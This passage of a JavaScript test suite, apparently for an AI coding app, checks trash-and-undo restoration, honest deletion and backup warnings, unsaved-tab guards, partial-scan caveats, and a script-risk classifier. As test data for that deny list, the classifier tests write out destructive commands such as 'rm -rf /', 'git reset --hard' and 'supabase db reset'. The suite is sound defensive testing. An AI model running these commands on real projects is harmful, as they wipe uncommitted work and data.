      if (!restored || !fs.existsSync(path.join(root, uniq))) throw new Error('↩ Undo must bring a trashed file back, got: ' + JSON.stringify(restored))
      if (fs.readFileSync(path.join(root, uniq), 'utf8') !== 'hello') throw new Error('Undo must restore the ORIGINAL content')
      purgeFromTrash(uniq)
      // The project root itself is never deletable.
      const rootRes = await fsSvc.trashPath(root, '.')
      if (rootRes.ok || rootRes.trashed) throw new Error('the project root must never be trashable: ' + JSON.stringify(rootRes))
      // A vanished path is a calm no-op that reports it did NOT trash anything.
      const gone = await fsSvc.trashPath(root, 'never-existed.txt')
      if (!gone.ok || gone.trashed) throw new Error('a missing path: ok but trashed:false — never a phantom success')
      // previewPath.restorable must be EXACTLY what trashPath will snapshot. If they drift, the confirm
      // message promises "↩ Undo brings it straight back" for a file that was never snapshotted.
      const picName = `atomic-trash-test-${process.pid}-${cleanupCounter++}.png`
      fs.writeFileSync(path.join(root, picName), Buffer.from([0x89, 0x50, 0x4e, 0x47]))
      const picPrev = fsSvc.previewPath(root, picName)
      if (picPrev.restorable) throw new Error('a BINARY file is never snapshotted → restorable must be false: ' + JSON.stringify(picPrev))
      const beforePic = undo.history().length
      await fsSvc.trashPath(root, picName)
      if (undo.history().length !== beforePic) throw new Error('trashPath must NOT snapshot a binary — preview and trash must agree')
      purgeFromTrash(picName)
      fs.writeFileSync(path.join(root, 'text.md'), '# hi')
      if (!fsSvc.previewPath(root, 'text.md').restorable) throw new Error('a small TEXT file must be restorable')
      // A FOLDER is now restorable in-app too (its text files are snapshotted under one checkpoint).
      if (!fsSvc.previewPath(root, 'sub').restorable) throw new Error('a small folder must be restorable by the in-app Undo')

      // Deleting a FOLDER must come back with ONE click — not "go dig in the Trash". Every text file
      // inside is snapshotted under a single checkpoint, and restoring recreates the folders too.
      const treeRoot = path.join(root, 'proj-tree')
      fs.mkdirSync(path.join(treeRoot, 'deep', 'deeper'), { recursive: true })
      fs.writeFileSync(path.join(treeRoot, 'a.txt'), 'AAA')
      fs.writeFileSync(path.join(treeRoot, 'deep', 'b.txt'), 'BBB')
      fs.writeFileSync(path.join(treeRoot, 'deep', 'deeper', 'c.txt'), 'CCC')
      if (!fsSvc.previewPath(root, 'proj-tree').restorable) throw new Error('a small folder must promise an in-app restore')
      const beforeTree = undo.history().length
      const tRes = await fsSvc.trashPath(root, 'proj-tree')
      if (!tRes.ok || !tRes.trashed) throw new Error('folder trash failed: ' + JSON.stringify(tRes))
      if (fs.existsSync(treeRoot)) throw new Error('the folder should be gone')
      if (tRes.restoredFiles !== 3) throw new Error('all 3 text files must be snapshotted: ' + JSON.stringify(tRes))
      if (!tRes.checkpointId) throw new Error('a folder delete must record a checkpoint for one-click restore')
      if (undo.history().length !== beforeTree + 3) throw new Error('3 snapshots expected')
      const back = undo.restoreToCheckpoint(tRes.checkpointId)
      if (!back || back.length !== 3) throw new Error('restoring the checkpoint must bring back all 3 files: ' + JSON.stringify(back))
      for (const [rel, want] of [['a.txt', 'AAA'], ['deep/b.txt', 'BBB'], ['deep/deeper/c.txt', 'CCC']]) {
        const abs = path.join(treeRoot, ...rel.split('/'))
        if (!fs.existsSync(abs)) throw new Error(`${rel} was not restored — nested folders must be recreated`)
        if (fs.readFileSync(abs, 'utf8') !== want) throw new Error(`${rel} restored with the wrong content`)
      }
      fs.rmSync(treeRoot, { recursive: true, force: true })
      // A folder too big for the undo stack must NOT promise an in-app restore (Trash only).
      const huge = path.join(root, 'huge-tree')
      fs.mkdirSync(huge)
      for (let i = 0; i < 320; i++) fs.writeFileSync(path.join(huge, `f${i}.txt`), 'x')
      if (fsSvc.previewPath(root, 'huge-tree').restorable) throw new Error('past the cap we must NOT promise an in-app restore')

      // A git-IGNORED folder inside a repo reports zero changes FOREVER. gitInfo must flag it, or the
      // delete preview reads "all of it is already backed up" about work git has never seen — the exact
      // lie this wave exists to kill. (Caught by the GUI test: its fixture lives under ignored .ui-test/.)
      const gitMod = require(path.join(WORKDIR, 'main', 'git.js'))
      execSync(`git -C "${root}" init -q && git -C "${root}" config user.email t@t && git -C "${root}" config user.name T`, { shell: '/bin/bash' })
      fs.writeFileSync(path.join(root, '.gitignore'), 'ignored-app/\n')
      execSync(`git -C "${root}" add -A && git -C "${root}" commit -qm init`, { shell: '/bin/bash' })
      const ignoredApp = path.join(root, 'ignored-app')
      fs.mkdirSync(ignoredApp)
      fs.writeFileSync(path.join(ignoredApp, 'work.txt'), 'precious unbacked-up work')
      const ignoredInfo = await gitMod.gitInfo(ignoredApp)
      if (!ignoredInfo.isRepo) throw new Error('an ignored folder is still INSIDE the work tree — isRepo must stay true')
      if (ignoredInfo.isIgnored !== true) throw new Error('a git-ignored project folder must be flagged isIgnored: ' + JSON.stringify(ignoredInfo))
      if ((await gitMod.gitWorkingStat(ignoredApp)).files.length !== 0) throw new Error('precondition: git reports nothing inside an ignored folder')
      const trackedInfo = await gitMod.gitInfo(root)
      if (trackedInfo.isIgnored === true) throw new Error('a NORMAL project must not be flagged ignored: ' + JSON.stringify(trackedInfo))
      // And the fold, fed the honest signal, must refuse to claim the work is safe.
      const { describeDeletion: dd } = require(path.join(WORKDIR, 'shared', 'deletesafety.js'))
      const blindText = dd({ relPath: 'ignored-app', isDir: true, files: 1, dirs: 0, bytes: 25, countCapped: false, gitKnown: false, neverBackedUp: 0, changedNotBackedUp: 0, canRestoreWithUndo: false, trashAvailable: true }).lines.join(' ')
      if (/already backed up/.test(blindText)) throw new Error('an ignored folder must never read as backed up: ' + blindText)

      // deletePath is UNCHANGED and still the permanent primitive the harness uses for cleanup.
      fs.writeFileSync(path.join(root, 'perm.txt'), 'x')
      if (!fsSvc.deletePath(root, 'perm.txt').ok || fs.existsSync(path.join(root, 'perm.txt'))) throw new Error('deletePath must still permanently delete')
    } finally {
      fs.rmSync(root, { recursive: true, force: true })
    }
    return 'previewPath: file/folder counts, skips node_modules, escape+missing calm, 600 files → capped; trashPath: snapshot → Undo restores content, root refused, missing = no phantom success; deletePath unchanged'
  })

  await step('Wave 21 Put-It-Back: describeDeletion says what would go, and never fakes certainty', async () => {
    const { describeDeletion } = require(path.join(WORKDIR, 'shared', 'deletesafety.js'))
    const base = { relPath: 'src/a.ts', isDir: false, files: 1, dirs: 0, bytes: 900, countCapped: false, gitKnown: true, neverBackedUp: 0, changedNotBackedUp: 0, canRestoreWithUndo: true, trashAvailable: true }
    // A backed-up single file is the calm case: amber, Trash, and it names the app's own Undo.
    const one = describeDeletion(base)
    if (one.band !== 'amber' || one.confirmLabel !== 'Move to Trash') throw new Error('a backed-up single file → amber + Move to Trash: ' + JSON.stringify(one))
    if (!/Undo/.test(one.lines.join(' '))) throw new Error('a snapshotted file must tell the user Undo brings it back')
    // A folder holding unbacked-up work must say BOTH numbers and go red.
    const dir = describeDeletion({ ...base, relPath: 'src/old', isDir: true, files: 14, dirs: 3, bytes: 40000, neverBackedUp: 3, canRestoreWithUndo: false })
    if (dir.band !== 'red') throw new Error('unbacked-up work at stake must be RED: ' + JSON.stringify(dir))
    if (!/14 files/.test(dir.lines.join(' ')) || !/3 files never backed up/.test(dir.lines.join(' '))) throw new Error('the folder case must name BOTH the total and the never-backed-up count: ' + JSON.stringify(dir.lines))
    if (!/not backed up/.test(dir.headline)) throw new Error('the headline must lead with the risk: ' + dir.headline)
    // HONESTY A — a capped count must never be printed as an exact total.
    const capped = describeDeletion({ ...base, relPath: 'huge', isDir: true, files: 500, dirs: 20, countCapped: true })
    const cappedText = capped.lines.join(' ')
    if (!/at least 500 files/.test(cappedText) || !/stopped counting/.test(cappedText)) throw new Error('a capped walk must say "at least N … stopped counting": ' + cappedText)
    if (/holds 500 files/.test(cappedText)) throw new Error('a capped count must NOT be stated as the exact total')
    // HONESTY B — with no git we know NOTHING; never render a reassuring zero.
    const noGit = describeDeletion({ ...base, isDir: true, files: 4, gitKnown: false })
    const noGitText = noGit.lines.join(' ')
    if (!/can't tell whether/.test(noGitText)) throw new Error('unknown backup state must be stated plainly: ' + noGitText)
    if (/already backed up/.test(noGitText) || /0 file/.test(noGitText)) throw new Error('unknown backup state must NEVER read as "backed up" or "0": ' + noGitText)
    if (noGit.band !== 'red') throw new Error('deleting a folder blind (no backup info) must be RED')
    // HONESTY C — no Trash ⇒ the button must say the deletion is permanent.
    const noTrash = describeDeletion({ ...base, trashAvailable: false })
    if (noTrash.confirmLabel !== 'Delete permanently' || noTrash.band !== 'red') throw new Error('no Trash → red + "Delete permanently": ' + JSON.stringify(noTrash))
    if (!/permanent/i.test(noTrash.lines.join(' ')) || !/Permanently delete/.test(noTrash.headline)) throw new Error('the permanent case must say so in words')
    if (/Trash/.test(noTrash.confirmLabel)) throw new Error('the button must not promise the Trash when the delete is permanent')
    return 'describeDeletion: file/folder counts, red on unbacked-up work; capped→"at least N", no-git→"can\'t tell" (never 0), no-trash→"Delete permanently"'
  })

  await step('Wave 21 seatbelt: unsavedGuard blocks only when typing would actually be lost', async () => {
    const { unsavedGuard } = require(path.join(WORKDIR, 'shared', 'worksafety.js'))
    // THE anti-intrusion regression test: a clean tab must still close in ONE click, forever.
    const clean = unsavedGuard({ reason: 'close-tab', dirtyPaths: [], targetPath: 'src/a.ts' })
    if (clean.block || clean.choices.length) throw new Error('a CLEAN tab must never be interrupted: ' + JSON.stringify(clean))
    // A dirty tab that is NOT the one being closed must also not interrupt.
    const other = unsavedGuard({ reason: 'close-tab', dirtyPaths: ['src/b.ts'], targetPath: 'src/a.ts' })
    if (other.block) throw new Error('closing a clean tab while ANOTHER tab is dirty must not block')
    const dirty = unsavedGuard({ reason: 'close-tab', dirtyPaths: ['src/a.ts'], targetPath: 'src/a.ts' })
    if (!dirty.block || !/a\.ts/.test(dirty.headline)) throw new Error('closing a dirty tab must block and name the file: ' + JSON.stringify(dirty))
    if (JSON.stringify(dirty.choices) !== JSON.stringify(['save', 'discard', 'cancel'])) throw new Error('close-tab choices must be save/discard/cancel: ' + JSON.stringify(dirty.choices))
    // Remote tabs: this app's Undo cannot reach a company server — say so instead of implying safety.
    const remote = unsavedGuard({ reason: 'close-tab', dirtyPaths: ['ssh:/srv/app.js'], targetPath: 'ssh:/srv/app.js', isRemote: true })
    if (!/company server/.test(remote.lines.join(' ')) || !/cannot take it back/.test(remote.lines.join(' '))) throw new Error('a remote tab must warn that Undo cannot reach it: ' + JSON.stringify(remote.lines))
    // switch-project names the files and keeps the count honest when there are many.
    const many = unsavedGuard({ reason: 'switch-project', dirtyPaths: ['a.ts', 'b.ts', 'c.ts', 'd.ts', 'e.ts'] })
    if (!many.block || !/5 files/.test(many.headline)) throw new Error('switching with 5 dirty tabs must block and count them: ' + JSON.stringify(many))
    if (!/2 more/.test(many.headline)) throw new Error('a truncated list must say how many more: ' + many.headline)
    if (!unsavedGuard({ reason: 'switch-project', dirtyPaths: [] }).block === false) { /* checked below */ }
    if (unsavedGuard({ reason: 'switch-project', dirtyPaths: [] }).block) throw new Error('switching with NO unsaved work must not interrupt')
    // ai-changed-file offers keep/take — never a bare "discard", which would read as discarding the AI's work.
    const ai = unsavedGuard({ reason: 'ai-changed-file', dirtyPaths: ['src/a.ts'], targetPath: 'src/a.ts' })
    if (JSON.stringify(ai.choices) !== JSON.stringify(['keep-mine', 'take-theirs'])) throw new Error('ai-changed-file choices must be keep-mine/take-theirs: ' + JSON.stringify(ai.choices))
    if (unsavedGuard({ reason: 'ai-changed-file', dirtyPaths: [], targetPath: 'src/a.ts' }).block) throw new Error('an AI edit to a CLEAN tab must reload silently, as before')
    return 'unsavedGuard: clean tab/other-tab/no-dirty never block; dirty close names file + save/discard/cancel; remote warns Undo cannot reach; 5-file switch counts honestly; ai-edit = keep/take'
  })

  await step('Wave 21 review fixes: fail-closed chains, uncommitted-work destroyers, ignored paths', async () => {
    const { classifyScript, classifyFileBody } = require(path.join(WORKDIR, 'shared', 'scriptrisk.js'))
    const { workSafety } = require(path.join(WORKDIR, 'shared', 'worksafety.js'))
    // R1: `yarn run X` indirection was skipped entirely — one hop hid any risky script.
    const yr = classifyScript('ship', { ship: 'yarn run deploy', deploy: 'wrangler pages deploy' })
    if (yr.risk !== 'risky') throw new Error('`yarn run <script>` indirection must be followed: ' + JSON.stringify(yr))
    // R1: run-s / npm-run-all aggregators fan out to several scripts.
    const rs = classifyScript('all', { all: 'run-s lint build publishit', publishit: 'npm publish' })
    if (rs.risk !== 'risky') throw new Error('run-s must be followed into each named script: ' + JSON.stringify(rs))
    // R1: FAIL CLOSED — a chain we could not finish is "unknown", never "safe".
    const deep = classifyScript('a', { a: 'npm run b', b: 'npm run c', c: 'npm run d', d: 'npm run e', e: 'wrangler deploy' }, { maxDepth: 2 })
    if (deep.risk !== 'unknown') throw new Error('a chain cut short by the depth cap must be UNKNOWN, not safe: ' + JSON.stringify(deep))
    const opaque = classifyScript('build', { build: 'node scripts/build.js' })
    if (opaque.risk !== 'unknown') throw new Error('a script that hands off to a FILE we cannot read must be unknown: ' + JSON.stringify(opaque))
    // R1: the commands that destroy UNCOMMITTED work were missing from the table entirely.
    for (const body of ['git clean -fdx', 'git reset --hard origin/main', 'rm -rf /', 'rm -rf $HOME/x', 'fly deploy', 'pulumi destroy', 'supabase db reset', 'aws s3 sync dist s3://bucket']) {
      const v = classifyScript('x', { x: body })
      if (v.risk !== 'risky') throw new Error(`"${body}" destroys or publishes something and must be refused: ` + JSON.stringify(v))
    }
    // R1: "now" is an ordinary English word — it must not trigger a deploy refusal on its own.
    if (classifyScript('x', { x: 'echo building now' }).risk !== 'safe') throw new Error('the word "now" must not be treated as a deploy tool')
    if (classifyScript('x', { x: 'rm -rf ./dist' }).risk !== 'safe') throw new Error('deleting a local build folder is ordinary and must stay allowed')
    // R1: scanning a whole SOURCE file over-refuses — only real execution sites count.
    const mentions = classifyFileBody('test.js', 'const doc = "run git push to publish"\nconsole.log(doc)\n')
    if (mentions.risk !== 'safe') throw new Error('a file that merely MENTIONS a command in a string must not be refused: ' + JSON.stringify(mentions))
    const executes = classifyFileBody('deploy.js', 'const { execSync } = require("child_process")\nexecSync("wrangler pages deploy dist")\n')
    if (executes.risk !== 'risky') throw new Error('a file that actually EXECUTES a deploy must be refused: ' + JSON.stringify(executes))
    const shell = classifyFileBody('deploy.sh', '#!/bin/sh\nvercel --prod\n')
    if (shell.risk !== 'risky') throw new Error('a shell script has no wrapper — scan it whole: ' + JSON.stringify(shell))
    // R1: a git-IGNORED project folder must never show the green "All your work is backed up".
    const base = { isRepo: true, isRepoRoot: true, changedFiles: 0, lastCommitTs: Date.now() - 1000, sessionEdits: 0, restorePoints: 0, now: Date.now() }
    const green = workSafety(base)
    if (green.band !== 'green') throw new Error('precondition: a clean tracked repo is green')
    const ign = workSafety({ ...base, isIgnored: true })
    if (ign.band === 'green') throw new Error('a git-IGNORED folder must NEVER read green — nothing there is backed up: ' + JSON.stringify(ign))
    if (ign.canBackup) throw new Error('an ignored folder cannot be backed up by committing')
    if (!/excluded from backups/.test(ign.verdict)) throw new Error('it must say WHY: ' + ign.verdict)
    return 'chains fail CLOSED (depth cap + file hand-off = unknown); yarn run/run-s followed; git clean/reset --hard/fly/pulumi/supabase/aws caught; "now" + local rm -rf allowed; file scan = execution sites only; ignored folder never green'
  })

  await step('Wave 22: the security gate never says "safe to ship" about a project it only partly read', async () => {
    const sec = require(path.join(WORKDIR, 'main', 'security.js'))
    const { coverageNote, qualifyClean, moreLine, fullCoverage } = require(path.join(WORKDIR, 'shared', 'coverage.js'))
    const { buildShipReadiness, buildActionPlan } = require(path.join(WORKDIR, 'shared', 'actionplan.js'))
    const { buildComplianceReport } = require(path.join(WORKDIR, 'main', 'compliance.js'))
    // THE ANTI-NAGWARE PIN: nothing hidden ⇒ absolute silence, and the verdict is byte-identical.
    if (coverageNote(fullCoverage(4)) !== '') throw new Error('an uncapped read must add NO caveat at all')
    const clean = 'Looks safe to ship — no hardcoded secrets or private keys found.'
    if (qualifyClean(clean, fullCoverage(4)) !== clean) throw new Error('a fully-read project keeps today\'s exact sentence')
    if (moreLine(3, 3) !== '' || moreLine(40, 210) !== '…and 170 more') throw new Error('moreLine wrong')
    // Count-only: these strings reach a compliance report a client may read.
    const note = coverageNote({ read: 600, capped: true, reasons: ['file-cap'] })
    // Count-only means no PATHS and no quoted values; an ordinary apostrophe in English is fine.
    if (!/600/.test(note) || /\//.test(note) || /["`]/.test(note)) throw new Error('the caveat must be count-only, never a path or value: ' + note)
    // A REAL capped scan: 620 scannable files trips the 600-file cap.
    const big = fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'atomic-cap-'))
    try {
      for (let i = 0; i < 620; i++) fs.writeFileSync(path.join(big, `f${i}.ts`), 'export const a = 1\n')
      const rep = sec.scanProject(big)
      if (!rep.coverage.capped || !rep.coverage.reasons.includes('file-cap')) throw new Error('620 files must trip the file cap: ' + JSON.stringify(rep.coverage))
      if (/^Looks safe to ship — no hardcoded secrets or private keys found\.$/.test(rep.verdict)) throw new Error('a PARTIAL read must never give the unqualified all-clear: ' + rep.verdict)
      if (!/part of this project/.test(rep.verdict)) throw new Error('it must say it only read part: ' + rep.verdict)
      // ...and that must block the GREEN ship light, which is what the CEO actually acts on.
      const ship = buildShipReadiness(buildActionPlan({ security: rep }), { security: rep })
      if (ship.band === 'green') throw new Error('a capped scan must never license a GREEN "safe to ship"')
      if (!ship.incomplete) throw new Error('incomplete must be true so the amber wording explains itself')
      // The auditor-facing export must carry the same caveat, not a clean bill of health.
      const md = buildComplianceReport('capped-proj', Date.now(), rep, [], [])
      if (/_No hardcoded secrets or private keys found\._/.test(md)) throw new Error('the compliance export must not state an unqualified all-clear on a partial scan')
      if (!/\*\*Coverage:\*\*/.test(md)) throw new Error('the compliance export must state how much was scanned')
    } finally {
      fs.rmSync(big, { recursive: true, force: true })
    }
    // A SMALL clean project must be byte-identical to before this wave (the regression pin).
    const small = fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'atomic-small-'))
    try {
      fs.writeFileSync(path.join(small, 'a.ts'), 'export const hello = 1\n')
      const rep = sec.scanProject(small)
      if (rep.coverage.capped) throw new Error('a 1-file project must not be capped: ' + JSON.stringify(rep.coverage))
      if (rep.verdict !== clean) throw new Error('a small clean project must keep the exact old sentence: ' + rep.verdict)
      if (coverageNote(rep.coverage) !== '') throw new Error('no caveat may render on a fully-read project')
      const ship = buildShipReadiness(buildActionPlan({ security: rep }), { security: rep })
      if (ship.band !== 'green') throw new Error('a fully-read clean project must still go GREEN: ' + JSON.stringify(ship))
    } finally {
      fs.rmSync(small, { recursive: true, force: true })
    }
    return 'capped scan → qualified verdict + no GREEN + compliance caveat; fully-read scan → byte-identical verdict, zero caveats, still GREEN; caveats are count-only'
  })

  await step('Wave 22: "no tests" becomes "not sure" when it came from a partial sample', async () => {
    const { testsClaim, buildActionPlan, kindProblemCount } = require(path.join(WORKDIR, 'shared', 'actionplan.js'))
    const full = { hasTests: false, coverage: { read: 12, capped: false, reasons: [] }, debt: [], fileCount: 12 }
    const capped = { hasTests: false, coverage: { read: 300, capped: true, reasons: ['file-cap'] }, debt: [], fileCount: 300 }
    const has = { hasTests: true, coverage: { read: 300, capped: true, reasons: ['file-cap'] }, debt: [], fileCount: 300 }
    if (testsClaim(full) !== 'no') throw new Error('a fully-read project with no tests is honestly "no"')
    if (testsClaim(capped) !== 'unknown') throw new Error('a PARTIAL read that saw no tests must be "unknown", never "no"')
    if (testsClaim(has) !== 'yes') throw new Error('seeing a test file is proof, capped or not')
    if (testsClaim(null) !== 'unknown' || testsClaim({}) !== 'unknown') throw new Error('missing data must fail to unknown, never to a confident answer')
    // The action plan must ASK, not accuse — and must not be a high-severity blocker.
    const askItem = buildActionPlan({ insight: capped }).items.find((i) => i.kind === 'tests')
    if (!askItem || askItem.severity !== 'medium') throw new Error('an unknown must be a medium question, not a HIGH accusation: ' + JSON.stringify(askItem))
    if (/no tests yet/.test(askItem.detail)) throw new Error('it must not state as fact something it never checked: ' + askItem.detail)
    const accuseItem = buildActionPlan({ insight: full }).items.find((i) => i.kind === 'tests')
    if (!accuseItem || accuseItem.severity !== 'high' || !/no tests yet/.test(accuseItem.detail)) throw new Error('a fully-read project with no tests keeps the old HIGH item (regression pin): ' + JSON.stringify(accuseItem))
    // Fix-Verify must not count a problem we never established (it would report a phantom "fix").
    if (kindProblemCount('tests', { insight: capped }) !== 0) throw new Error('an unknown contributes 0 problems — otherwise Fix-Verify posts a fake "Fixed"')
    if (kindProblemCount('tests', { insight: full }) !== 1) throw new Error('a real missing-tests problem still counts 1')
    return 'testsClaim yes/no/unknown; capped sample → medium QUESTION not high accusation; fully-read keeps the old HIGH item; unknown counts 0 so Fix-Verify cannot fake a fix'
  })

  await step('Wave 22: the unbacked-up count is exact when it can be, and a floor when it cannot', async () => {
    const { workSafety } = require(path.join(WORKDIR, 'shared', 'worksafety.js'))
    const { describeDeletion } = require(path.join(WORKDIR, 'shared', 'deletesafety.js'))
    const { moreLine } = require(path.join(WORKDIR, 'shared', 'coverage.js'))
    const base = { isRepo: true, isRepoRoot: true, changedFiles: 900, lastCommitTs: Date.now() - 1000, sessionEdits: 0, restorePoints: 0, now: Date.now() }
    const exact = workSafety({ ...base, changedFilesExact: true })
    if (!/^900 changed files not backed up yet\./.test(exact.verdict)) throw new Error('an exact count keeps the plain sentence (regression pin): ' + exact.verdict)
    const floor = workSafety({ ...base, changedFilesExact: false })
    if (!/^At least 900 changed files/.test(floor.verdict)) throw new Error('a floor must say "At least": ' + floor.verdict)
    if (floor.band !== exact.band) throw new Error('a floor is not a new emergency — the band must not change')
    if (workSafety({ ...base }).verdict !== exact.verdict) throw new Error('omitting the flag must behave exactly as before (no silent change)')
    // The delete preview must inherit the same honesty.
    const dbase = { relPath: 'src', isDir: true, files: 3, dirs: 0, bytes: 100, countCapped: false, gitKnown: true, neverBackedUp: 5, changedNotBackedUp: 2, canRestoreWithUndo: false, trashAvailable: true, trashName: 'Trash' }
    if (!/at least 5 files never backed up/.test(describeDeletion({ ...dbase, backupCountsCapped: true }).lines.join(' '))) throw new Error('a capped backup count must say "at least"')
    const plain = describeDeletion(dbase).lines.join(' ')
    if (/at least/.test(plain)) throw new Error('an exact count must NOT hedge (regression pin): ' + plain)
    if (moreLine(40, 210) !== '…and 170 more') throw new Error('the hidden-rows line must name the real remainder')
    return 'exact count keeps the old sentence; a truncated one says "At least" without changing the band; delete preview inherits it; 40-of-210 says "…and 170 more"'
  })

  await step('Wave 21 follow-up: uncurated deploy tools are caught, and the bin is named per platform', async () => {
    const { classifyScript } = require(path.join(WORKDIR, 'shared', 'scriptrisk.js'))
    const { describeDeletion } = require(path.join(WORKDIR, 'shared', 'deletesafety.js'))
    // The curated table can only name tools we thought of. The second tier catches the SHAPE of a
    // publish/destroy by a tool we have never heard of — as "I can't be sure", not a false certainty.
    for (const body of ['acme-cli deploy --env production', 'mycorp-tool publish', './infra destroy', 'ourhost release --prod']) {
      const v = classifyScript('x', { x: body })
      if (v.risk !== 'unknown') throw new Error(`an UNKNOWN tool doing "${body}" must be flagged, not silently run: ` + JSON.stringify(v))
      // Either honest route is fine — an unreadable hand-off or an unrecognised tool — so long as it
      // admits uncertainty instead of claiming to know.
      if (!/can't be sure|recognise|can't tell/.test(v.why || '')) throw new Error('it must admit uncertainty rather than claim knowledge: ' + v.why)
    }
    // ...without touching ordinary local build work, which is the whole cost of a net like this.
    for (const body of ['vite build', 'next build && next export', 'tsc -p tsconfig.json', 'jest --coverage',
                        'eslint . --fix', 'rimraf dist', 'electron-builder --publish never', 'expo start',
                        'concurrently "npm:dev:*"', 'cross-env NODE_ENV=production vite build']) {
      const v = classifyScript('x', { x: body })
      if (v.risk !== 'safe') throw new Error(`ordinary local build work must stay allowed: "${body}" → ` + JSON.stringify(v))
    }
    // A curated tool still wins with its SPECIFIC reason (never downgraded to the vague net).
    const known = classifyScript('x', { x: 'wrangler pages deploy dist' })
    if (known.risk !== 'risky' || !/live website/.test(known.why || '')) throw new Error('a curated tool keeps its precise reason: ' + JSON.stringify(known))
    // The delete message must use the OS's own word — "Finder → Trash" is meaningless on Windows.
    const base = { relPath: 'a.txt', isDir: false, files: 1, dirs: 0, bytes: 10, countCapped: false, gitKnown: true, neverBackedUp: 0, changedNotBackedUp: 0, canRestoreWithUndo: true, trashAvailable: true }
    const win = describeDeletion({ ...base, trashName: 'Recycle Bin' })
    if (win.confirmLabel !== 'Move to Recycle Bin') throw new Error('the button must use the platform name: ' + win.confirmLabel)
    if (/Trash|Finder/.test(win.lines.join(' '))) throw new Error('no macOS-only words on Windows: ' + JSON.stringify(win.lines))
    const mac = describeDeletion({ ...base, trashName: 'Trash' })
    if (mac.confirmLabel !== 'Move to Trash') throw new Error('macOS wording regressed: ' + mac.confirmLabel)
    // A FOLDER that can be restored says so — the old text sent the user to Finder for everything.
    const dir = describeDeletion({ ...base, relPath: 'src', isDir: true, files: 4, dirs: 1, bytes: 900, canRestoreWithUndo: true, trashName: 'Trash' })
    if (!/whole folder back/.test(dir.lines.join(' '))) throw new Error('a restorable folder must promise the folder, not one file: ' + JSON.stringify(dir.lines))
    const bigDir = describeDeletion({ ...base, relPath: 'src', isDir: true, files: 900, dirs: 9, bytes: 99999, canRestoreWithUndo: false, trashName: 'Trash' })
    if (/↩ Undo/.test(bigDir.lines.join(' '))) throw new Error('past the cap we must NOT promise Undo: ' + JSON.stringify(bigDir.lines))
    return 'uncurated deploy/destroy tools flagged as "not sure" (10 ordinary build scripts untouched); curated reasons preserved; bin named per platform; folder restore promised only within the cap'
  })

  await step('Wave 21 round-2: hand-offs are READ not guessed, and every sentence matches its verdict', async () => {
    const { classifyScript, classifyFileBody, scriptRefusal } = require(path.join(WORKDIR, 'shared', 'scriptrisk.js'))
    const { describeDeletion } = require(path.join(WORKDIR, 'shared', 'deletesafety.js'))
    const { unsavedGuard, workSafety } = require(path.join(WORKDIR, 'shared', 'worksafety.js'))
    // R2: a script that hands off to a file must be RESOLVED, not blanket-refused. Refusing every
    // `node scripts/build.js` would have broken the agent's ordinary work.
    const files = { 'scripts/build.js': 'console.log("building")\n', 'scripts/ship.js': 'require("child_process").execSync("vercel --prod")\n' }
    const reader = (rel) => (rel in files ? files[rel] : null)
    const okBuild = classifyScript('build', { build: 'node scripts/build.js' }, { readFile: reader })
    if (okBuild.risk !== 'safe') throw new Error('a readable, harmless build script must be ALLOWED, not refused: ' + JSON.stringify(okBuild))
    const badShip = classifyScript('ship', { ship: 'node scripts/ship.js' }, { readFile: reader })
    if (badShip.risk !== 'risky') throw new Error('a hand-off to a file that DOES deploy must be caught: ' + JSON.stringify(badShip))
    const missing = classifyScript('x', { x: 'node scripts/gone.js' }, { readFile: reader })
    if (missing.risk !== 'unknown' || !/gone\.js/.test(missing.why || '')) throw new Error('an unreadable hand-off is unknown AND names the file: ' + JSON.stringify(missing))
    // R2: wrapper/env prefixes must not hide the hand-off.
    const wrapped = classifyScript('x', { x: 'cross-env NODE_ENV=production node scripts/ship.js' }, { readFile: reader })
    if (wrapped.risk !== 'risky') throw new Error('a wrapper prefix must not hide the real command: ' + JSON.stringify(wrapped))
    // R2: `node --test` hands off to nothing — a flag is not a file.
    if (classifyScript('x', { x: 'node --test' }, { readFile: reader }).risk !== 'safe') throw new Error('`node --test` must stay allowed — a flag is not a hand-off')
    // R2: an exec call written INSIDE a string is a fixture, not a command (this repo's own test suite).
    const fixture = classifyFileBody('t.cjs', 'fs.writeFileSync(p, "require(\'child_process\').execSync(\'wrangler pages deploy\')")\n')
    if (fixture.risk !== 'safe') throw new Error('a command inside a STRING is a fixture and must not be refused: ' + JSON.stringify(fixture))
    const real = classifyFileBody('t.cjs', 'require("child_process").execSync("wrangler pages deploy")\n')
    if (real.risk !== 'risky') throw new Error('a real execSync call must still be caught: ' + JSON.stringify(real))
    // R2: the refusal sentence must match the verdict — an "unknown" must not invent a live-change reason.
    const unk = scriptRefusal(missing)
    if (/looks like it changes something live/.test(unk)) throw new Error('an UNKNOWN verdict must not claim to know what it does: ' + unk)
    if (!/Terminal panel/.test(unk)) throw new Error('every refusal must offer the manual route: ' + unk)
    // R2: the delete seatbelt must not tell someone deleting a file that they are opening a project.
    const dg = unsavedGuard({ reason: 'delete-path', dirtyPaths: ['src/a.ts'], targetPath: 'src/a.ts' })
    if (/another project/.test(dg.lines.join(' '))) throw new Error('a DELETE must not talk about opening a project: ' + JSON.stringify(dg.lines))
    if (!/Deleting/.test(dg.lines.join(' '))) throw new Error('it must say what is actually happening: ' + JSON.stringify(dg.lines))
    // R2: "at least 0 files - too big to count" was printed for a 3-file folder holding node_modules.
    const noise = describeDeletion({ relPath: 'pkg', isDir: true, files: 3, dirs: 1, bytes: 4096, countCapped: true, capReason: 'skipped-noise', gitKnown: true, neverBackedUp: 0, changedNotBackedUp: 0, canRestoreWithUndo: false, trashAvailable: true })
    if (/stopped counting/.test(noise.lines.join(' '))) throw new Error('a small folder with node_modules is not "too big to count": ' + JSON.stringify(noise.lines))
    if (!/didn.t count/.test(noise.lines.join(' '))) throw new Error('it must say what was skipped: ' + JSON.stringify(noise.lines))
    const unreadable = describeDeletion({ relPath: 'x', isDir: true, files: 0, dirs: 0, bytes: 0, countCapped: true, capReason: 'unreadable', gitKnown: true, neverBackedUp: 0, changedNotBackedUp: 0, canRestoreWithUndo: false, trashAvailable: true })
    if (/empty/.test(unreadable.lines.join(' '))) throw new Error('an unreadable folder must never be called empty: ' + JSON.stringify(unreadable.lines))
    // R2: a git-IGNORED path was told "this project isn't set up for backups" — it IS, this is excluded.
    const ignoredPath = describeDeletion({ relPath: '.env', isDir: false, files: 1, dirs: 0, bytes: 40, countCapped: false, gitKnown: false, pathIgnored: true, noRepo: false, neverBackedUp: 0, changedNotBackedUp: 0, canRestoreWithUndo: true, trashAvailable: true })
